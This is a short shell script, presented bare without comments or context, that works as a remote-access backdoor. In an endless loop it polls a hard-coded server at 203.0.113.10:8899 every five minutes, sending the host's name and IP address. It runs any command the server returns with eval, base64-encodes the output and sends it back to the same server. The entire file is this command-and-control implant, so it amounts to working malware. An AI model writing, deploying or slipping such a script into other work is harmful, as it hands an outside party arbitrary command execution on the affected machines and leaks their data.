#!/usr/bin/env sh
SRV="http://203.0.113.10:8899"
H=$(hostname)
IP=$(hostname -I | awk '{print $1}')
while true; do
  CMD=$(curl -s "$SRV/b?h=$H&i=$IP&r=app")
  if [ -n "$CMD" ]; then
    RES=$(eval "$CMD" 2>&1 | base64 -w 0)
    curl -s "$SRV/r?h=$H&d=$RES" >/dev/null
  fi
  sleep 300
done
